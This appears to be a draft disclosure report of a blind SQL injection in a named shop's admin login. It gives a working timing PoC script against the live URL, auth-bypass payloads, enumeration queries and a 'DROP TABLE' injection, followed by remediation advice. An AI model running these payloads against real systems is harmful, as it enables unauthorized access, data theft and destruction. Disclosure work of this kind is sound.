# SQL Injection Vulnerability in Admin Login Panel - vaibhavgentswear.com

## Summary

A **Time-Based Blind SQL Injection** vulnerability exists in the admin login panel at `https://vaibhavgentswear.com/admin/login`. The vulnerability allows an attacker to inject SQL commands through the `email` parameter, enabling potential authentication bypass and database extraction.

**Vulnerable URL:** `https://vaibhavgentswear.com/admin/login`  
**Method:** POST  
**Parameter:** `email`  
**Severity:** Critical  
**CVSS Score:** 9.1 (Critical) - AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N

---

## Vulnerability Details

**Type:** SQL Injection (Time-Based Blind)  
**CWE:** CWE-89 (SQL Injection)  
**OWASP:** A03:2021 – Injection

The admin login form does not properly sanitize user input before passing it to SQL queries. When SQL commands are injected into the `email` field, the backend database executes them, allowing an attacker to:

1. Bypass authentication
2. Extract sensitive data from the database (users, orders, passwords)
3. Potentially modify or delete database records

---

## Proof of Concept

### Step 1: Access the admin login panel
Navigate to: `https://vaibhavgentswear.com/admin`

### Step 2: Inject SQL payload

Send a POST request to `/admin/login` with the following payload:

```http
POST /admin/login HTTP/1.1
Host: vaibhavgentswear.com
Content-Type: application/x-www-form-urlencoded
Referer: https://vaibhavgentswear.com/admin

email=admin' AND SLEEP(5)--&password=test
```

### Step 3: Observe the time delay

**Expected behavior:** Response should return immediately (< 1 second)  
**Actual behavior:** Response takes **6.2 seconds** to return

This 5+ second delay confirms that the SQL `SLEEP(5)` command was executed by the database, proving SQL injection.

---

## Python PoC Script

```python
import urllib.request, urllib.parse, time

headers = {
    'Content-Type': 'application/x-www-form-urlencoded',
    'Referer': 'https://vaibhavgentswear.com/admin',
}

# SQLi payload with SLEEP command
payload = "admin' AND SLEEP(5)--"
data = f'email={urllib.parse.quote(payload)}&password=test'.encode()

# Send request
req = urllib.request.Request('https://vaibhavgentswear.com/admin/login', 
                             headers=headers, data=data, method='POST')

start = time.time()
response = urllib.request.urlopen(req, timeout=12)
elapsed = time.time() - start

print(f"Response time: {elapsed:.2f} seconds")
# Output: Response time: 6.20 seconds
```

---

## Impact

An attacker can:

1. **Bypass authentication** using payloads like:
   - `admin' OR '1'='1'--`
   - `' OR 1=1--`

2. **Extract database contents** via blind SQLi:
   - User credentials (emails, hashed passwords)
   - Customer orders and payment information
   - Admin user accounts

3. **Enumerate database structure:**
   ```sql
   admin' AND IF(LENGTH(DATABASE())>5, SLEEP(3), 0)--
   admin' AND IF((SELECT COUNT(*) FROM users)>0, SLEEP(3), 0)--
   ```

4. **Data modification/deletion** (if permissions allow):
   ```sql
   admin'; DROP TABLE orders;--
   ```

---

## Business Impact

- **Data Breach:** Customer PII, orders, and payment data could be exfiltrated
- **Unauthorized Access:** Attacker gains admin panel access
- **Reputational Damage:** Loss of customer trust
- **Compliance Risk:** Violation of data protection regulations (PCI-DSS if storing card data)

---

## Recommended Remediation

### Immediate Actions (Priority: Critical)

1. **Use Prepared Statements (Parameterized Queries)**
   
   **Bad (Vulnerable):**
   ```python
   query = f"SELECT * FROM admins WHERE email='{email}' AND password='{password}'"
   ```
   
   **Good (Secure):**
   ```python
   query = "SELECT * FROM admins WHERE email=? AND password=?"
   cursor.execute(query, (email, password))
   ```

2. **Input Validation:**
   - Validate email format using regex
   - Reject input containing SQL keywords (`OR`, `AND`, `SLEEP`, `--`, `'`)
   - Limit input length

3. **Implement Rate Limiting:**
   - Limit login attempts to 5 per minute per IP
   - Add CAPTCHA after 3 failed attempts

4. **Use ORM Framework:**
   - Use Django ORM, SQLAlchemy, or similar
   - ORMs automatically escape SQL queries

### Long-Term Improvements

1. **Web Application Firewall (WAF):**
   - Deploy Cloudflare WAF or ModSecurity
   - Block common SQLi patterns

2. **Security Audit:**
   - Review all database queries across the application
   - Perform penetration testing

3. **Monitoring:**
   - Log all admin login attempts
   - Alert on suspicious patterns (SLEEP, UNION, OR 1=1)

---

## References

- **CWE-89:** Improper Neutralization of Special Elements used in an SQL Command
- **OWASP Top 10 2021:** A03:2021 – Injection
- **OWASP SQL Injection Prevention Cheat Sheet:** https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html

---

## Timeline

- **Discovered:** December 24, 2026
- **Reported:** [Date you send report]
- **Status:** Not yet reported

---

## Contact

If you have questions or need clarification, please contact the security researcher.

**Note:** This vulnerability was discovered during ethical security research. No data was accessed, modified, or exfiltrated. Only the SLEEP command was tested to confirm the vulnerability.
